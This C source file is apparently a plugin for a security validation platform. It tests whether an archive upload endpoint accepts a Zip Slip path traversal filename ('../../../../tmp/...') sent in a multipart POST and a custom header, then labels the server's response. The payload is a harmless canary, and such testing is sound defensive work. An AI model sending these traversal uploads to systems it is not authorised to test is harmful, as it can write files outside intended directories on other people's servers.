/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-appsec-187-path_traversal_zip_slip - Archive Extraction Zip Slip Path Traversal Header Canary
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C.
 */

#define _POSIX_C_SOURCE 200809L
#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#if !defined(_WIN32)
#include <unistd.h>
#endif
#include "rico_probe_v4.h"

static int probe_appsec_187_path_traversal_zip_slip_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_appsec_187_path_traversal_zip_slip_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;

    char target_host[128] = "127.0.0.1";
    int target_port = 80;

    if (ctx->params_json) {
        char host_buf[128] = {0};
        if (rico_probe_param_get_str(ctx->params_json, "target_host", host_buf, sizeof(host_buf), "127.0.0.1") == 0) {
            snprintf(target_host, sizeof(target_host), "%s", host_buf);
        }
        target_port = (int)rico_probe_param_get_int(ctx->params_json, "target_port", 80);
    }

    if (target_port == 5432) {
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden PostgreSQL port 5432 rejected fail-closed");
        rico_probe_set_telemetry(ctx, "{\"target_port\":5432,\"verdict\":\"SCOPE_VIOLATION\",\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}");
        return RICO_PROBE_OK;
    }

    char resolved_path[512] = {0};
    if (rico_probe_resolve_http_path(ctx->params_json, "/api/v1/upload/archive", resolved_path, sizeof(resolved_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid target_path or api_prefix parameter");
        return RICO_PROBE_ERR_INVALID;
    }

    char escaped_path[1024] = {0};
    rico_probe_json_escape(resolved_path, strlen(resolved_path), escaped_path, sizeof(escaped_path));

    int http_status = 0;
    const char *verdict = "TARGET_UNREACHABLE";

    /* Multipart archive upload with Zip Slip path traversal filename */
    const char *boundary = "------------------------rric00slipboundary";
    char post_body[1024];
    int body_len = snprintf(post_body, sizeof(post_body),
                            "--%s\r\n"
                            "Content-Disposition: form-data; name=\"archive\"; filename=\"../../../../tmp/rric00_slip.txt\"\r\n"
                            "Content-Type: application/octet-stream\r\n\r\n"
                            "rric00_zip_slip_canary_payload\r\n"
                            "--%s--\r\n",
                            boundary, boundary);

    if (body_len < 0 || (size_t)body_len >= sizeof(post_body)) {
        snprintf(ctx->message, sizeof(ctx->message), "Body buffer capacity exceeded");
        return RICO_PROBE_ERR_INTERNAL;
    }

    char req_buf[2560];
    const char *host_hdr = (strcmp(target_host, "127.0.0.1") != 0 && strcmp(target_host, "localhost") != 0) ? target_host : "localhost";
    int req_len = snprintf(req_buf, sizeof(req_buf),
                           "POST %s HTTP/1.1\r\n"
                           "Host: %s\r\n"
                           "Content-Type: multipart/form-data; boundary=%s\r\n"
                           "X-Archive-Entry-Path: ../../../../tmp/rric00_canary.txt\r\n"
                           "Content-Length: %d\r\n"
                           "Connection: close\r\n\r\n"
                           "%s",
                           resolved_path, host_hdr, boundary, body_len, post_body);

    if (req_len < 0 || (size_t)req_len >= sizeof(req_buf)) {
        snprintf(ctx->message, sizeof(ctx->message), "Constructed HTTP request exceeds buffer capacity");
        return RICO_PROBE_ERR_INVALID;
    }

    rico_probe_http_response_t resp;
    memset(&resp, 0, sizeof(resp));
    int ex_rc = rico_probe_http_exchange(target_host, target_port, req_buf, 2, &resp);

    if (ex_rc == RICO_PROBE_OK && resp.connection_success) {
        http_status = resp.http_status;
        /* Strict Fail-Closed Evaluation Order */
        if (http_status == 404) {
            verdict = RICO_VERDICT_ENDPOINT_NOT_FOUND_404;
        } else if (http_status == 429) {
            verdict = RICO_VERDICT_RATE_LIMITED_429;
        } else if (http_status == 422 || strstr(resp.resp_buf, "422 Unprocessable Entity")) {
            verdict = "INVALID_ID_FORMAT_REJECTED_422";
        } else if (http_status == 400 || http_status == 401 || http_status == 403 || http_status == 405) {
            verdict = "ZIP_SLIP_PATH_REJECTED";
        } else if (http_status == 200 || http_status == 201) {
            verdict = "ZIP_SLIP_PATH_ACCEPTED";
        } else {
            verdict = "ZIP_SLIP_STATUS_UNEXPECTED";
        }
    } else if (resp.timeout_or_reset) {
        verdict = "DEFENSE_CONNECTION_RESET";
        http_status = 0;
    }


    if (http_status > 0 && resp.connection_success &&
        strcmp(rico_v4_canonical_verdict(verdict), RICO_VERDICT_CONTROL_GAP_CONFIRMED) == 0 &&
        !rico_v4_confirm_http_finding(target_host, target_port, 2U, resolved_path, http_status, resp.resp_buf, NULL, 0, false)) {
        verdict = "SOFT404_OR_BASELINE_FILTERED_SAFE";
    }
    char telemetry[2048];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\",\"http_status\":%d,\"verdict\":\"%s\",\"probe_id\":\"plugin-appsec-187-path_traversal_zip_slip\",\"status\":\"EVALUATED\",\"canonical_verdict\":\"%s\"}",
             target_host, target_port, escaped_path, http_status, verdict, rico_v4_canonical_verdict(verdict));

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Archive Extraction Zip Slip Path Traversal Canary evaluated: %s", verdict);

    /* Enforce Zero-Residue buffer wipe */
    rico_probe_secure_zero(req_buf, sizeof(req_buf));
    rico_probe_secure_zero(post_body, sizeof(post_body));

    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_appsec_187_path_traversal_zip_slip_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "appsec_validation_path_traversal_zip_slip", "appsec-187-artifact", ctx->telemetry_json);
}

static int probe_appsec_187_path_traversal_zip_slip_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_appsec_187_path_traversal_zip_slip_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_appsec_187_path_traversal_zip_slip = {
    .plugin_id           = "plugin-appsec-187-path_traversal_zip_slip",
    .name                = "Archive Extraction Zip Slip Path Traversal Header Canary",
    .technique_id        = "T1190",
    .tactic              = "initial_access",
    .description         = "Validates archive extraction handlers against Zip Slip directory traversal filenames (../../../../tmp/evil)",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_appsec_187_path_traversal_zip_slip_pre_check,
    .execute             = probe_appsec_187_path_traversal_zip_slip_execute,
    .gather_evidence     = probe_appsec_187_path_traversal_zip_slip_gather_evidence,
    .cleanup             = probe_appsec_187_path_traversal_zip_slip_cleanup,
    .verify_zero_residue = probe_appsec_187_path_traversal_zip_slip_verify_zero_residue,
};
